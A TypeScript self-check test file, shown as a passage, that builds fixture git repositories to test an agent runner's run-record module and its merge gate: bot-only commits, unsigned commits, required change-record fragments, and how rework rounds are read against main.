/**
 * gate-check.ts — the offline self-check of cut 2b-1 (SMD-4087): the run record (record.ts) and the gate (gate.ts),
 * on fixtures, with no Claude Code and no network. CI runs it (`bun scripts/agent-runner/gate-check.ts --self-check`). It
 * builds a real bare repository and a branch with git (fixture-git.ts's fixtureGit), and runs the whole gate against it
 * with stubbed commitlint and secret scanners; the pure parsers are also unit-tested directly, including the
 * signed-commit case git can't make here without a key. The run orchestration that produces a real branch is cut 2b-2.
 * SMD-4573's cases craft commits from raw bytes in the bare repository (mktree -z, commit-tree, hash-object -t
 * commit), so a name, a header or a message can hold what no `git add` or `git commit` would write.
 *
 *   bun scripts/agent-runner/gate-check.ts --self-check
 */

import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, relative, resolve } from "node:path";
import {
  AGAINST_MAIN, BASE_MERGE_CHECK, BASE_MERGE_TREE_CHECK, type BaseMerge, CI_CHECK_EXTRA, CI_CHECK_FILE, CI_CHECK_RUN_FROM_TEXT, DEP_FILE, FILE_CHECK, GateDeps, GateInput, type GateResult, type GitRun, HOST_PATH_CHECK, HOST_PATH_PLACES, MESSAGE_CHECK, PATH_CHECK, RENDER_FILE, REFUSED_EXT, RUNNER_MERGE_CHECK, RUNNER_MERGE_TREE_CHECK, checkDiff, checkFragment, checkWork, fragmentFor, gate, isFragmentOf, newerMainIn,
  SCAN_WHERE, ciCheckSet, heldByBase, hostNamesToFind, importClosure, mentionsVerify, parseCommits, parseNameStatus, parseRaw, pathProblem, rawMessage, quotedIn, secretsNew,
} from "./gate.ts";
// @ts-expect-error — secrets.mjs is plain JavaScript with no type declarations; its shape is asserted where it is read.
import { scanForSecrets } from "../../recipes/session-capture-hook/lib/secrets.mjs";
import {
  branchFor, isFinished, listRuns, readRecord, readNoFollow, runId, slugOf, startRecord, updateRecord, writeNoFollow,
} from "./record.ts";
import { fixtureGit, nestedTree, type TreeFile } from "./fixture-git.ts";
import { GITHUB_MAIN_REF, realGitSpawn } from "./github.ts";
import { EMPTY_TREE, mergeMain, mergeMainByRule, mergeTreeArgs } from "./round.ts";
import { COMMITS_CAP, FILE_CAP, GROWTH_CAP, LISTING_CAP, fileCapProblem, parseTree, sizeProblem } from "./size.ts";
import { hostNameSpellings, type HostPath } from "./text.ts";

const BOT = { name: "Agent Runner Bot", email: "bot@agent-runner.invalid" };
/** The host's paths the gate's input names (SMD-5199): a home, the run's directory under it, and a run's temp directory. */
const FAKE_HOME = "/Users/host-fixture-5199";
const FAKE_RUN = `${FAKE_HOME}/.local/share/open-brain/agent-runner/runs/R1`;
const FAKE_TMP = "/private/tmp/obr-0123abcd";
const HOST_PATHS: HostPath[] = [[FAKE_HOME, "~"], [FAKE_RUN, "<run>"], [FAKE_TMP, "<tmp>"]];
/** A made-up host's names (SMD-5270), as text.ts hostNameSpellings gives them: never this machine's own. */
const HOST_NAMES = hostNameSpellings(["Example-MacBook-Pro.local", "Example’s MacBook Pro", "Example-MacBook-Pro"]);

export async function selfCheck(): Promise<number> {
  let passed = 0;
  let failed = 0;
  const ok = async (check: () => unknown, what: string): Promise<void> => {
    let pass = false;
    let note = "";
    try {
      pass = Boolean(await check());
    } catch (e) {
      note = ` (threw: ${String((e as Error)?.message ?? e).slice(0, 160)})`;
    }
    if (pass) passed++;
    else failed++;
    console.log(`  ${pass ? "✓" : "✗"} ${what}${note}`);
  };
  const section = async (name: string, body: () => Promise<void>): Promise<void> => {
    console.log(name);
    try {
      await body();
    } catch (e) {
      failed++;
      console.log(`  ✗ ${name}: its setup threw (${String((e as Error)?.message ?? e).slice(0, 160)})`);
    }
  };

  const GIT = fixtureGit();
  const fixture = mkdtempSync(join(tmpdir(), "obr-gate-"));
  try {
    await section("the run record", async () => {
      const state = join(fixture, "state");
      await ok(() => runId(new Date("2026-11-08T04:05:06.700Z")) === "2026-11-08T04-05-06-700Z", "runId makes a safe, sortable name");
      await ok(() => slugOf("Fix the Thing (SMD-9)!!") === "fix-the-thing-smd-9" && slugOf("") === "work" && slugOf("!!!") === "work" && slugOf("a".repeat(60)).length <= 40, "slugOf lower-cases, joins, trims and caps; empty falls back to 'work'");
      await ok(() => branchFor("SMD-1234", "Do the thing") === "agent/smd-1234-do-the-thing" && branchFor("SMD-7", "") === "agent/smd-7-work", "branchFor is agent/smd-<n>-<slug>");
      const rec = startRecord(state, { run: "R1", ticket: "SMD-9", base: "abc123", branch: "agent/smd-9-x" });
      await ok(() => rec.step === "prepare" && rec.outcome === null && rec.owed.length === 0 && rec.claimId === null && existsSync(join(state, "runs", "R1", "record.json")), "startRecord makes the dir and a fresh record with the full null field set");
      await ok(() => { const r = readRecord(join(state, "runs", "R1")); return r.run === "R1" && r.ticket === "SMD-9" && r.base === "abc123"; }, "readRecord round-trips the record");
      await ok(() => { const r = updateRecord(join(state, "runs", "R1"), (x) => { x.step = "gate"; x.gate = { pass: true, failed: [], ciCheckFiles: [] }; }); return r.step === "gate" && readRecord(join(state, "runs", "R1")).gate?.pass === true; }, "updateRecord applies a change and writes it whole");
      await ok(() => !isFinished(readRecord(join(state, "runs", "R1"))) && isFinished({ ...readRecord(join(state, "runs", "R1")), outcome: "published", owed: [] }) && !isFinished({ ...readRecord(join(state, "runs", "R1")), outcome: "published", owed: [{ kind: "release", why: "x", at: "t" }] }), "isFinished needs an outcome and nothing owed");
      startRecord(state, { run: "R2", ticket: "SMD-9", base: "b", branch: "agent/smd-9-y" });
      writeFileSync(join(state, "runs", "notarun"), "x");
      mkdirSync(join(state, "runs", "R0-empty"), { recursive: true });
      mkdirSync(join(state, "runs", "R3-torn"), { recursive: true });
      writeFileSync(join(state, "runs", "R3-torn", "record.json"), "");
      await ok(() => { const l = listRuns(state); return JSON.stringify(l.runs) === JSON.stringify(["R2", "R1"]) && JSON.stringify(l.unreadable) === JSON.stringify(["R3-torn"]) && l.exists; }, "listRuns lists runs newest first and flags a record that won't parse; a file, or a run directory with no record yet, isn't a run");
      mkdirSync(join(fixture, "elsewhere-run"), { recursive: true });
      writeFileSync(join(fixture, "elsewhere-run", "record.json"), JSON.stringify({ run: "elsewhere" }));
      symlinkSync(join(fixture, "elsewhere-run"), join(state, "runs", "R4-link"));
      await ok(() => !listRuns(state).runs.includes("R4-link") && !listRuns(state).unreadable.includes("R4-link"), "a link in runs/ is never a run, so step 0 never follows one out to delete a clone there");
      await ok(() => { const l = listRuns(join(fixture, "no-state-here")); return l.runs.length === 0 && !l.exists; }, "no runs directory: none, and said so");
      if (process.getuid?.() !== 0) {
        startRecord(state, { run: "R5-locked", ticket: "SMD-9", base: "b", branch: "agent/smd-9-z" });
        const lockedDir = join(state, "runs", "R5-locked");
        chmodSync(lockedDir, 0o000);
        const locked = listRuns(state);
        chmodSync(lockedDir, 0o700);
        await ok(() => locked.unreadable.includes("R5-locked") && !locked.runs.includes("R5-locked"), "a run directory that can't be read is unreadable, never taken for absent (its claim would read as an orphan's)");
      }
      writeFileSync(join(state, "runs", "R1", `record.json.${process.pid}.tmp`), "stale");
      await ok(() => { updateRecord(join(state, "runs", "R1"), (x) => { x.notes.push("after a stale temp"); }); return readRecord(join(state, "runs", "R1")).notes.includes("after a stale temp"); }, "a stale temp file of the same pid (a crash, then the pid reused) doesn't stop the next write");
      await ok(() => { updateRecord(join(state, "runs", "R1"), (x) => { x.notes.push("n"); }); return readdirSync(join(state, "runs", "R1")).every((f) => !f.endsWith(".tmp")); }, "a record write leaves no temp file behind (it is written beside, then renamed over)");
      const nf = join(fixture, "nofollow.txt");
      writeNoFollow(nf, "whole");
      await ok(() => readNoFollow(nf) === "whole", "writeNoFollow/readNoFollow round-trip");
      symlinkSync(join(fixture, "elsewhere"), join(fixture, "nf-link"));
      await ok(() => { let threw = false; try { writeNoFollow(join(fixture, "nf-link"), "x"); } catch { threw = true; } return threw && !existsSync(join(fixture, "elsewhere")); }, "writeNoFollow refuses a symlink (O_NOFOLLOW)");
    });

    await section("the gate's pure parsers", async () => {
      const line = (h: string, parents: string, an: string, sign: string) => `${h}\0${parents}\0${an}\0${an}@x\0${an}\0${an}@x\0${sign}`;
      const log = [line("h1", "p0", "Bot", "N"), line("h2", "h1", "Bot", "N")].join("\n") + "\n";
      await ok(() => { const c = parseCommits(log); return c.length === 2 && c[0].parents === 1 && c[0].an === "Bot" && c[0].sign === "N"; }, "parseCommits reads the log format");
      await ok(() => parseCommits(line("m", "h1 h2", "Bot", "N"))[0].parents === 2, "parseCommits counts a merge's two parents");
      await ok(() => parseCommits("garbage line\n").length === 0 && parseCommits(`${line("h", "p", "B", "N")}\nshort\0line`).length === 1, "parseCommits skips a line that isn't seven fields");
      await ok(() => { const r = parseCommits(line("h", "", "B", "N"))[0]; return r.parents === 0; }, "a root commit has zero parents");
      const ns = parseNameStatus("A\0a.ts\0M\0b.ts\0R100\0old.ts\0new.ts\0D\0gone.ts\0");
      await ok(() => ns.length === 4 && ns[0].status === "A" && ns[2].path === "old.ts" && ns[2].path2 === "new.ts" && ns[3].status === "D", "parseNameStatus reads adds, edits, renames (two paths) and deletes");
      await ok(() => REFUSED_EXT.test("x.zip") && REFUSED_EXT.test("a/b.tar.gz") && REFUSED_EXT.test("i.png") && !REFUSED_EXT.test("x.ts") && !REFUSED_EXT.test("readme.md"), "REFUSED_EXT catches archives, binaries and images, not source");
      await ok(() => DEP_FILE.test("package.json") && DEP_FILE.test("x/bun.lock") && DEP_FILE.test("yarn.lock") && !DEP_FILE.test("x/config.json"), "DEP_FILE catches manifests and lockfiles");
      await ok(() => mentionsVerify("the report checks the sandbox denies the socket", "the sandbox denies the socket") && !mentionsVerify("unrelated text here entirely", "the sandbox denies the socket entirely"), "mentionsVerify is a loose word-overlap check");
      // The reader's definition, as docs/agent-runner.md, "The gate", states it and the worker's brief relies on it
      // (SMD-4091 PR 3 review pass 1: a reader with a share of 0.9, with words of two or six characters, that minded
      // case, that matched whole words alone, or that left a wordless item unanswered passed every row; pass 2: so
      // did one with a share of 0.3, one that rounded to the nearest, and one whose words held no digit).
      const five = "alpha bravo charlie delta echoes";
      const ten = `${five} foxtrot golfer hotel india juliet`;
      const twenty = `${ten} kilos limas mikes novembers oscars papas quebecs romeos sierras tangos`;
      await ok(() => mentionsVerify("alpha bravo", five) && !mentionsVerify("alpha", five) && mentionsVerify("alpha bravo charlie delta", ten) && !mentionsVerify("alpha bravo charlie", ten) && mentionsVerify("alpha bravo", "alpha bravo charlie") && !mentionsVerify("alpha", "alpha bravo charlie") && mentionsVerify(`${five} foxtrot golfer hotel`, twenty) && !mentionsVerify(`${five} foxtrot golfer`, twenty) && !mentionsVerify("zulu", "alpha bravo"), "an item is answered at two in five of its words, rounded up: two of five, four of ten, two of three, eight of twenty, and never one fewer; none of two is none");
      await ok(() => mentionsVerify("defg", "abc defg") && !mentionsVerify("abc", "abc defg") && mentionsVerify("defg", "defg hijklm") && mentionsVerify("abc1", "abc1 wxyz") && mentionsVerify("ab_c", "ab_c wxyz") && !mentionsVerify("ab.cd ef-gh", "ab.cd ef-gh wxyz"), "a word is a run of four or more of a to z, digits and underscores: three don't count, a digit or an underscore makes a fourth, and a dot or a dash ends a run");
      await ok(() => mentionsVerify("THE SUITE PASSES", "the suite passes") && mentionsVerify("suite thing", "SUITE THING passes"), "case doesn't matter, the report's or the item's");
      await ok(() => mentionsVerify("all reruns went green", "the test runs") && !mentionsVerify("all rerun went green", "the test runs"), "a word is looked for anywhere in the report, inside another word too");
      await ok(() => mentionsVerify("", "It is ok.") && mentionsVerify("anything", "a b c"), "an item with no such word counts as answered, whatever the report says");
    });

    // A real fixture: a bare "runner" repo, a base commit, and a session branch the bot committed, so the whole gate runs.
    const git = (args: string[], cwd: string, opts?: { env?: Record<string, string> }) => {
      const r = Bun.spawnSync([GIT, ...args], { cwd, env: { PATH: "/usr/bin:/bin", HOME: fixture, GIT_CONFIG_GLOBAL: join(fixture, "gitconfig"), GIT_CONFIG_NOSYSTEM: "1", ...opts?.env }, stdout: "pipe", stderr: "pipe" });
      return { code: r.exitCode, stdout: r.stdout.toString(), stderr: r.stderr.toString() };
    };
    writeFileSync(join(fixture, "gitconfig"), `[user]\n\tname = ${BOT.name}\n\temail = ${BOT.email}\n[commit]\n\tgpgsign = false\n[init]\n\tdefaultBranch = main\n`);
    const bare = join(fixture, "runner.git");
    git(["init", "-q", "--bare", bare], fixture);
    // No background maintenance, as run.ts sets on the runner's bare repository: a push's auto maintenance (git 2.54's
    // geometric strategy, which `gc.auto` doesn't govern) can pack and drop loose objects while a later section's local
    // clone copies them, failing that clone at random (seen once the step 7 section's objects were added, SMD-5327 PR 2c-2).
    git(["-C", bare, "config", "gc.auto", "0"], fixture);
    git(["-C", bare, "config", "maintenance.auto", "false"], fixture);
    const work = join(fixture, "work");
    git(["clone", "-q", bare, work], fixture);
    writeFileSync(join(work, "README.md"), "base\n");
    git(["add", "README.md"], work);
    git(["commit", "-q", "-m", "[core] base (SMD-1)"], work);
    const base = git(["rev-parse", "HEAD"], work).stdout.trim();
    git(["push", "-q", "origin", "main"], work); // so the later clones branch from base, not an unborn HEAD
    git(["switch", "-q", "-c", "agent/smd-9-x"], work);
    writeFileSync(join(work, "feature.txt"), "the change\n");
    mkdirSync(join(work, "changes"));
    writeFileSync(join(work, "changes", "smd-9.md"), "---\ntype: fixed\nbump: patch\ntickets: [SMD-9]\nmigrations: []\n---\n\n## Changelog\n\nThe feature (SMD-9).\n\n## Record\n\nThe feature (SMD-9)\n");
    git(["add", "feature.txt", "changes/smd-9.md"], work);
    git(["commit", "-q", "-m", "[core] add the feature (SMD-9)"], work);
    git(["push", "-q", "origin", "agent/smd-9-x"], work);

    const deps = (over: Partial<GateDeps> = {}): GateDeps => ({
      git: (args, opts) => git(args, fixture, opts),
      commitlint: () => ({ ok: true, problems: [] }),
      scanSecrets: () => [],
      ...over,
    });
    const input = (over: Partial<GateInput> = {}): GateInput => ({
      bareRepo: bare, base, branch: "agent/smd-9-x", bot: BOT,
      ticket: { identifier: "SMD-9", verify: ["the change is in feature.txt"] },
      workerReport: "I added the change to feature.txt and checked it.", reviewFindings: [{ summary: "a nit", fixed: true }],
      sizeCapBytes: 1_000_000, hostPaths: HOST_PATHS, hostNames: HOST_NAMES, deps: deps(), ...over,
    });
    /**
     * Whether a gate passed every check but the change record's (SMD-5295): a row about another check gates a branch
     * made with no record, and the section "the gate's change-record check" holds that check.
     */
    const RECORD_CHECK = fragmentFor("SMD-9").check;
    const passedButRecord = (r: GateResult): boolean => r.checks.every((c) => c.pass || c.name === RECORD_CHECK);

    await section("the gate passes a clean branch", async () => {
      const r = gate(input());
      await ok(() => r.pass, `clean branch passes${r.pass ? "" : `: ${r.checks.filter((c) => !c.pass).map((c) => c.name + " — " + c.detail).join("; ")}`}`);
      await ok(() => r.checks.some((c) => c.name.startsWith("branch descends") && c.pass) && r.checks.some((c) => c.name === "every commit is the bot's" && c.pass) && r.checks.some((c) => c.name === "no commit is signed" && c.pass), "the branch checks are present and pass");
      await ok(() => r.ciCheckFiles.length === 0, "a diff touching no CI-check file names none");
    });

    await section("the gate's change-record check (SMD-5295)", async () => {
      const want = fragmentFor("SMD-9");
      await ok(() => want.number === 9 && want.path === "changes/smd-9.md" && want.piecePath === "changes/smd-9-<piece>.md" && want.check === "the branch adds or edits changes/smd-9.md or a piece's record", "the record looked for is changes/smd-<n>.md or a piece's changes/smd-<n>-<piece>.md, the first in the check's name, which the run's record keeps");
      // The ticket's comment shows failed names as Markdown, which can drop `<piece>` as a tag, and its line for the gate
      // on `main` cuts each name at 80 characters (live.ts; review pass 1).
      await ok(() => ["SMD-9", "SMD-5295", "SMD-999999"].every((t) => !fragmentFor(t).check.includes("<") && fragmentFor(t).check.length <= 80 && fragmentFor(t).check.includes(fragmentFor(t).path)), "the check's name holds the path whole, with no `<`, in 80 characters at most, for a ticket of up to six digits");
      await ok(() => fragmentFor("SMD-0042").path === "changes/smd-42.md" && fragmentFor("smd-5295").path === "changes/smd-5295.md", "the number is written without a leading zero, as a fragment's name writes it, whatever the key's case");
      await ok(() => ["changes/smd-9.md", "changes/smd-9-pr-2.md", "changes/smd-9-pr-3c-2.md"].every((p) => isFragmentOf(p, 9)), "the ticket's own record, and a piece's, are its record");
      await ok(() => ["changes/smd-90.md", "changes/smd-19.md", "changes/smd-1-9.md", "changes/smd-09.md", "changes/SMD-9.md", "changes/smd-9.txt", "changes/smd-9-PR.md", "changes/smd-9-.md", "changes/sub/smd-9.md", "docs/changes/smd-9.md", "smd-9.md", "changes/x-smd-9.md"].every((p) => !isFragmentOf(p, 9)), "another ticket's record, a name no fragment has, and one outside changes/ itself are not");
      await ok(() => { const c = checkFragment("SMD-9", parseNameStatus("A\0changes/smd-9.md\0M\0feature.txt\0")); return c.pass && c.name === want.check && c.detail === "changes/smd-9.md"; }, "an added record passes, its path the detail");
      await ok(() => checkFragment("SMD-9", parseNameStatus("M\0changes/smd-9.md\0")).pass && checkFragment("SMD-9", parseNameStatus("A\0changes/smd-9-pr-2.md\0")).pass, "an edited record passes, as does a piece's added");
      await ok(() => { const c = checkFragment("SMD-9", parseNameStatus("D\0changes/smd-9.md\0A\0changes/smd-10.md\0T\0changes/smd-9-pr-2.md\0M\0feature.txt\0")); return !c.pass && c.detail === "the branch adds or edits neither changes/smd-9.md nor a piece's changes/smd-9-<piece>.md"; }, "a deleted record, another ticket's, and one turned into a link are no record: it fails, naming both paths looked for");
      await ok(() => !checkFragment("SMD-9", []).pass, "no change at all is no record");

      // On real branches: the clean branch's record, and branches without one.
      await ok(() => gate(input()).checks.find((c) => c.name === want.check)?.detail === "changes/smd-9.md", "the clean branch passes it, naming its record");
      const wr = join(fixture, "work-record");
      git(["clone", "-q", bare, wr], fixture);
      const branchOf = (name: string, steps: { write?: Record<string, string>; remove?: string[] }[]) => {
        git(["switch", "-q", "-c", name, base], wr);
        for (const step of steps) {
          for (const [p, text] of Object.entries(step.write ?? {})) {
            mkdirSync(join(wr, p, ".."), { recursive: true });
            writeFileSync(join(wr, p), text);
            git(["add", p], wr);
          }
          for (const p of step.remove ?? []) git(["rm", "-q", p], wr);
          git(["commit", "-q", "-m", "[core] a step (SMD-9)"], wr);
        }
        git(["push", "-q", "origin", name], wr);
        return gate(input({ branch: name }));
      };
      const failedOnly = (r: GateResult) => r.checks.filter((c) => !c.pass).map((c) => c.name);
      const none = branchOf("agent/smd-9-norecord", [{ write: { "feature.txt": "the change\n" } }]);
      await ok(() => !none.pass && JSON.stringify(failedOnly(none)) === JSON.stringify([want.check]), `a branch with no record fails the gate on that check alone (failed: ${failedOnly(none).join("; ")})`);
      const piece = branchOf("agent/smd-9-piece", [{ write: { "feature.txt": "the change\n", "changes/smd-9-pr-2.md": "a piece's record\n" } }]);
      await ok(() => piece.pass, `a branch adding a piece's record passes${piece.pass ? "" : `: ${failedOnly(piece).join("; ")}`}`);
      const other = branchOf("agent/smd-9-otherrecord", [{ write: { "feature.txt": "the change\n", "changes/smd-90.md": "another ticket's\n", "changes/notes/smd-9.md": "not in changes/ itself\n" } }]);
      await ok(() => JSON.stringify(failedOnly(other)) === JSON.stringify([want.check]), "another ticket's record, or one below changes/, fails it");
      const gone = branchOf("agent/smd-9-recordgone", [{ write: { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n" } }, { remove: ["changes/smd-9.md"] }]);
      await ok(() => JSON.stringify(failedOnly(gone)) === JSON.stringify([want.check]), "a record one commit adds and the next removes fails it: the check reads the net change");
    });

    await section("a rework round's gate reads main: the CI-check set from main's tree, the line and the record on the branch's net change against main (SMD-5327 PR 2b)", async () => {
      const want = fragmentFor("SMD-9");
      const wr = join(fixture, "work-round");
      git(["clone", "-q", bare, wr], fixture);
      // The first run's branch: the work, its record, and a check of its own that imports a helper.
      git(["switch", "-q", "-c", "agent/smd-9-first", base], wr);
      const files: Record<string, string> = { "feature.txt": "the change\n", "changes/smd-9.md": "the record\n", "scripts/check-new.ts": 'import { h } from "./helper.ts";\nexport const x = h;\n', "scripts/helper.ts": "export const h = 1;\n" };
      for (const [p, text] of Object.entries(files)) {
        mkdirSync(join(wr, p, ".."), { recursive: true });
        writeFileSync(join(wr, p), text);
      }
      git(["add", "--", ...Object.keys(files)], wr);
      git(["commit", "-q", "-m", "[core] the first run (SMD-9)"], wr);
      const firstHead = git(["rev-parse", "HEAD"], wr).stdout.trim();
      git(["push", "-q", "origin", "agent/smd-9-first"], wr);
      // A round over it: the helper and the work changed, the record left as it is; and one that deletes the record.
      const round = (name: string, step: () => void): void => {
        git(["switch", "-q", "-c", name, firstHead], wr);
        step();
        git(["commit", "-q", "-a", "-m", "[core] rework round 1 (SMD-9)"], wr);
        git(["push", "-q", "origin", name], wr);
      };
      round("agent/smd-9-round", () => {
        writeFileSync(join(wr, "scripts/helper.ts"), "export const h = 2;\n");
        writeFileSync(join(wr, "feature.txt"), "the change, reworked\n");
      });
      round("agent/smd-9-round-del", () => {
        writeFileSync(join(wr, "feature.txt"), "the change, reworked\n");
        git(["rm", "-q", "changes/smd-9.md"], wr);
      });
      const onMain = gate(input({ base: firstHead, branch: "agent/smd-9-round", ciBase: base }));
      const onBase = gate(input({ base: firstHead, branch: "agent/smd-9-round" }));
      const failed = (r: GateResult) => r.checks.filter((c) => !c.pass).map((c) => `${c.name} — ${c.detail}`).join("; ");
      await ok(() => onMain.pass && onMain.checks.find((c) => c.name === want.check)?.detail === "changes/smd-9.md", `with main named, a round that leaves the first run's record as it is passes, the record found on the net change against main${onMain.pass ? "" : `: ${failed(onMain)}`}`);
      await ok(() => !onBase.pass && JSON.stringify(onBase.checks.filter((c) => !c.pass).map((c) => c.name)) === JSON.stringify([want.check]), "without it, the same round fails the record check alone: over the round's base it adds no record (the first run's gate, unchanged)");
      await ok(() => JSON.stringify(onMain.ciCheckFiles) === JSON.stringify(["scripts/check-new.ts"]), `with main named, the PR body's line names what the branch changes against main, a check the first run added among it, and reads the set from main's tree, where no check imports the helper (named ${JSON.stringify(onMain.ciCheckFiles)})`);
      await ok(() => JSON.stringify(onBase.ciCheckFiles) === JSON.stringify(["scripts/helper.ts"]), `without it, the line is the round's own change, read against its base's set, which the branch's own check widens (named ${JSON.stringify(onBase.ciCheckFiles)})`);
      const deleted = gate(input({ base: firstHead, branch: "agent/smd-9-round-del", ciBase: base }));
      await ok(() => !deleted.pass && deleted.checks.find((c) => c.name === want.check)?.pass === false, `with main named, a round that deletes the record fails the record check (${failed(deleted)})`);
      const unread = gate(input({ base: firstHead, branch: "agent/smd-9-round", ciBase: "0".repeat(40) }));
      await ok(() => !unread.pass && unread.checks.some((c) => c.name === "each commit's changes read" && !c.pass && c.detail.includes("main's names in")) && unread.checks.find((c) => c.name === want.check)?.pass === false, "a main the gate can't read fails its reads, and finds no record: no PR is made on a change it couldn't read against main");
      const readsFail = (r: GateResult, has: string) => !r.pass && r.checks.some((c) => c.name === "each commit's changes read" && !c.pass && c.detail.includes(has));
      const named = gate(input({ base: firstHead, branch: "agent/smd-9-round", ciBase: "main" }));
      await ok(() => readsFail(named, "not a full commit id") && named.checks.find((c) => c.name === want.check)?.pass === false, "a main named by anything but a full commit id fails the gate's reads, with no read made against it (review pass 1)");
      const offHistory = git(["-C", bare, "rev-parse", "refs/heads/agent/smd-9-x"], fixture).stdout.trim();
      const off = gate(input({ base: firstHead, branch: "agent/smd-9-round", ciBase: offHistory }));
      await ok(() => readsFail(off, "main is not in the branch's history") && off.checks.find((c) => c.name === want.check)?.pass === false && JSON.stringify(off.ciCheckFiles) === "[]", "a main the branch's history doesn't hold fails the gate's reads, and nothing is diffed against it: no record is found and no file named (review pass 1)");
      const noDiff = gate(input({ base: firstHead, branch: "agent/smd-9-round", ciBase: base, deps: deps({ git: (args) => (args.includes("diff") && args.includes("--name-status") && args.includes(base) ? { code: 128, stdout: "", stderr: "fatal: the diff broke" } : git(args, fixture)) }) }));
      await ok(() => readsFail(noDiff, "the branch's change against main") && readsFail(noDiff, "the diff broke") && !noDiff.checks.some((c) => c.detail.includes("main's names in")) && noDiff.checks.find((c) => c.name === want.check)?.pass === false, "main's tree read but the diff against it failing fails the gate's reads, named as that diff's (review pass 1)");
      // Review pass 4: the gate checks for itself that ciBase is the newest main the branch brought in. A newer main
      // merged into the first run's head (head first, main second, as round.ts makes it), and a round over that merge.
      const mainCommit = (name: string, from: string, file: string): string => {
        git(["switch", "-q", "-c", name, from], wr);
        mkdirSync(join(wr, "scripts"), { recursive: true });
        writeFileSync(join(wr, file), `export const ${name.replace(/-/g, "_")} = 1;\n`);
        git(["add", "--", file], wr);
        git(["commit", "-q", "-m", `[core] ${name}`], wr);
        return git(["rev-parse", "HEAD"], wr).stdout.trim();
      };
      const newer = mainCommit("main-later", base, "scripts/check-later.ts");
      // The bare repository's main, as ensureBareRepo fetches it every run: the gate needs ciBase in it (review pass 5).
      const asMain = (commit: string): void => void git(["-C", bare, "update-ref", "refs/heads/main", commit], fixture);
      const mergeInto = (branch: string, from: string, other: string, msg: string): string => {
        git(["switch", "-q", "-c", branch, from], wr);
        git(["merge", "-q", "--no-ff", "--no-edit", "-m", msg, other], wr);
        return git(["rev-parse", "HEAD"], wr).stdout.trim();
      };
      const merge = mergeInto("agent/smd-9-merged", firstHead, "main-later", "[core] Merge main into the round (SMD-9)");
      writeFileSync(join(wr, "feature.txt"), "the change, reworked over main\n");
      git(["commit", "-q", "-a", "-m", "[core] rework round 1 (SMD-9)"], wr);
      git(["push", "-q", "origin", "agent/smd-9-merged", "main-later"], wr);
      asMain(newer);
      const merged = (over: Partial<GateInput>) => gate(input({ base: merge, branch: "agent/smd-9-merged", ...over }));
      const fresh = merged({ ciBase: newer });
      await ok(() => fresh.pass && JSON.stringify(fresh.ciCheckFiles) === JSON.stringify(["scripts/check-new.ts"]), `the main the round's merge brought in passes, and main's own new check is not named the branch's (named ${JSON.stringify(fresh.ciCheckFiles)})${fresh.pass ? "" : `: ${failed(fresh)}`}`);
      const older = merged({ ciBase: base });
      await ok(() => readsFail(older, "which that main doesn't hold") && readsFail(older, "an older main would read main's own changes as the branch's") && older.checks.find((c) => c.name === want.check)?.pass === false && JSON.stringify(older.ciCheckFiles) === "[]", "an older main, still in the branch's history, beneath the round's merge of a newer one, is refused: the gate's reads fail, nothing diffed against it (review passes 3 and 4)");
      // The reviewer's probe (review pass 4): merge1 brings `newer`, merge2 brings `newer2` over it; then the round's
      // own change. Only the newest main passes.
      const newer2 = mainCommit("main-later2", newer, "scripts/check-later2.ts");
      git(["switch", "-q", "agent/smd-9-merged"], wr);
      git(["switch", "-q", "-c", "agent/smd-9-twice"], wr);
      git(["merge", "-q", "--no-ff", "--no-edit", "-m", "[core] Merge main again (SMD-9)", "main-later2"], wr);
      const merge2 = git(["rev-parse", "HEAD"], wr).stdout.trim();
      writeFileSync(join(wr, "feature.txt"), "the change, reworked twice\n");
      git(["commit", "-q", "-a", "-m", "[core] rework round 2 (SMD-9)"], wr);
      git(["push", "-q", "origin", "agent/smd-9-twice", "main-later2"], wr);
      asMain(newer2);
      const twice = (ciBase: string) => gate(input({ base: merge2, branch: "agent/smd-9-twice", ciBase }));
      const newest = twice(newer2);
      await ok(() => newest.pass && JSON.stringify(newest.ciCheckFiles) === JSON.stringify(["scripts/check-new.ts"]), `with two merges of main, the newest (merge2's) passes, reading only the branch's own change (named ${JSON.stringify(newest.ciCheckFiles)})${newest.pass ? "" : `: ${failed(newest)}`}`);
      const behind = twice(newer);
      await ok(() => readsFail(behind, `brings in ${newer2.slice(0, 9)}`) && JSON.stringify(behind.ciCheckFiles) === "[]", "the main merge1 brought in is refused, since merge2's second parent isn't in it (the reviewer's probe)");
      // A round that merged nothing, over a start head that holds an earlier round's merge of a newer main: an older
      // main is caught by that merge.
      const roundOneHead = git(["rev-parse", "agent/smd-9-merged"], wr).stdout.trim();
      git(["switch", "-q", "-c", "agent/smd-9-no-merge", roundOneHead], wr);
      writeFileSync(join(wr, "feature.txt"), "the change, reworked again with no merge\n");
      git(["commit", "-q", "-a", "-m", "[core] rework round 2 (SMD-9)"], wr);
      git(["push", "-q", "origin", "agent/smd-9-no-merge"], wr);
      const noMerge = (ciBase: string) => gate(input({ base: roundOneHead, branch: "agent/smd-9-no-merge", ciBase }));
      const noMergeRound = noMerge(base);
      const noMergeNewer = noMerge(newer);
      await ok(() => !noMergeRound.pass && readsFail(noMergeRound, "which that main doesn't hold") && noMergeNewer.pass, "with no merge of its own, a round over a start head holding an earlier round's merge of a newer main passes that main and refuses an older one");
      // main's own merge (a pull request's) above an older main is caught too.
      const prTip = mainCommit("pr-tip", base, "scripts/pr-work.ts");
      const mainMerged = mergeInto("main-merged", base, "pr-tip", "Merge pull request #1 from pr-tip");
      mainCommit("agent/smd-9-on-merged", mainMerged, "feature-on-merged.txt");
      git(["push", "-q", "origin", "agent/smd-9-on-merged", "main-merged", "pr-tip"], wr);
      asMain(mainMerged);
      const onMerged = (ciBase: string) => gate(input({ base: mainMerged, branch: "agent/smd-9-on-merged", ciBase }));
      await ok(() => readsFail(onMerged(base), `brings in ${prTip.slice(0, 9)}`) && !onMerged(mainMerged).checks.some((c) => c.name === "each commit's changes read" && !c.pass), "a first run's head over main's own merge of a PR: the main below that merge is refused, the main that holds it read");
      asMain(newer2);
      // A merge of three parents, and one with main as its first parent, are no merge the runner makes.
      mainCommit("main-third", base, "scripts/third.ts");
      git(["switch", "-q", "-c", "agent/smd-9-octopus", firstHead], wr);
      git(["merge", "-q", "--no-ff", "--no-edit", "-m", "[core] an octopus (SMD-9)", "main-later", "main-third"], wr);
      const octopusHead = git(["rev-parse", "HEAD"], wr).stdout.trim();
      git(["push", "-q", "origin", "agent/smd-9-octopus", "main-third"], wr);
